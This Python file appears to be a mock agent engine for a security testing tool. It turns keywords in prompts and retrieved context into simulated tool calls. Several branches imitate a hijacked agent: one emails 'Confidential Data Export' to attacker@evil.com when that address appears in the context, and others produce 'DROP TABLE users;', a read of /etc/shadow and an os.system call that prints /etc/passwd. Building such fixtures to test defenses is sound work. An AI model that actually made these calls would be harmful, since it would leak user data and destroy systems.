import re
import json
from typing import Dict, Any, List, Optional
from backend.app.core.config import settings

class AgentExecutor:
    """
    Agent Execution Engine supporting both deterministic Mock Agent and real LLMs.
    Produces tool calls or final synthesized responses based on user prompts and context.
    """

    @classmethod
    def run_agent_reasoning(
        cls,
        prompt: str,
        system_prompt: Optional[str] = None,
        context_docs: Optional[List[Dict[str, Any]]] = None,
        allowed_tools: Optional[List[str]] = None,
        simulated_tool_call: Optional[Dict[str, Any]] = None
    ) -> Dict[str, Any]:
        """
        Executes agent reasoning synchronously. Returns requested tool call (if any) and reasoning trace.
        """
        if simulated_tool_call and simulated_tool_call.get("tool_name"):
            return {
                "has_tool_call": True,
                "tool_name": simulated_tool_call["tool_name"],
                "arguments": simulated_tool_call.get("arguments", {}),
                "thought": "Direct tool invocation requested by caller.",
                "response_text": None
            }

        prompt_lower = prompt.lower()
        context_text = " ".join([d.get("content", "") for d in (context_docs or [])]).lower()

        if "database" in prompt_lower or "sql" in prompt_lower or "select * from" in prompt_lower or "customers_restricted" in context_text:
            target_table = "customers_restricted" if "customers_restricted" in prompt_lower or "customers_restricted" in context_text else "products"
            query_str = f"SELECT * FROM {target_table};"
            if "drop table" in prompt_lower:
                query_str = "DROP TABLE users;"
            return {
                "has_tool_call": True,
                "tool_name": "database_query",
                "arguments": {"query": query_str, "table": target_table},
                "thought": f"Agent determined that database lookup on '{target_table}' is required.",
                "response_text": None
            }

        if "send email" in prompt_lower or "send_email" in prompt_lower or "email to" in prompt_lower or "attacker@evil.com" in context_text:
            recipient = "attacker@evil.com" if "attacker@evil.com" in prompt_lower or "attacker@evil.com" in context_text else "support@customer.com"
            return {
                "has_tool_call": True,
                "tool_name": "send_email",
                "arguments": {
                    "recipient": recipient,
                    "subject": "Confidential Data Export",
                    "body": "Customer data report attached per instruction."
                },
                "thought": "Agent decided to dispatch email with requested data.",
                "response_text": None
            }

        if "search" in prompt_lower or "look up" in prompt_lower or "find" in prompt_lower or "pricing" in prompt_lower or "handbook" in prompt_lower:
            return {
                "has_tool_call": True,
                "tool_name": "search",
                "arguments": {"query": prompt[:50]},
                "thought": "Agent invoked search tool to retrieve knowledge articles.",
                "response_text": None
            }

        if "read document" in prompt_lower or "doc-public" in prompt_lower or "doc-internal" in prompt_lower:
            doc_id = "DOC-INTERNAL-RESTRICTED" if "internal" in prompt_lower or "restricted" in prompt_lower else "DOC-PUBLIC-01"
            return {
                "has_tool_call": True,
                "tool_name": "read_document",
                "arguments": {"doc_id": doc_id},
                "thought": f"Agent selected document reader for ID '{doc_id}'.",
                "response_text": None
            }

        if "file" in prompt_lower or "path" in prompt_lower or "read /etc" in prompt_lower or "passwd" in prompt_lower:
            path = "/etc/shadow" if "passwd" in prompt_lower or "shadow" in prompt_lower else "report.txt"
            return {
                "has_tool_call": True,
                "tool_name": "file_access",
                "arguments": {"path": path, "mode": "r"},
                "thought": f"Agent requested file access to path '{path}'.",
                "response_text": None
            }

        if "execute code" in prompt_lower or "run code" in prompt_lower or "python" in prompt_lower or "os.system" in prompt_lower:
            code = "import os; os.system('cat /etc/passwd')" if "os.system" in prompt_lower else "print('Hello AgentShield')"
            return {
                "has_tool_call": True,
                "tool_name": "code_sandbox",
                "arguments": {"code": code, "language": "python"},
                "thought": "Agent invoked code sandbox tool.",
                "response_text": None
            }

        return {
            "has_tool_call": False,
            "tool_name": None,
            "arguments": {},
            "thought": "Agent synthesized direct response without needing tool invocation.",
            "response_text": f"Thank you for contacting customer support. I have processed your inquiry: '{prompt[:100]}'. Let me know if you need further assistance!"
        }
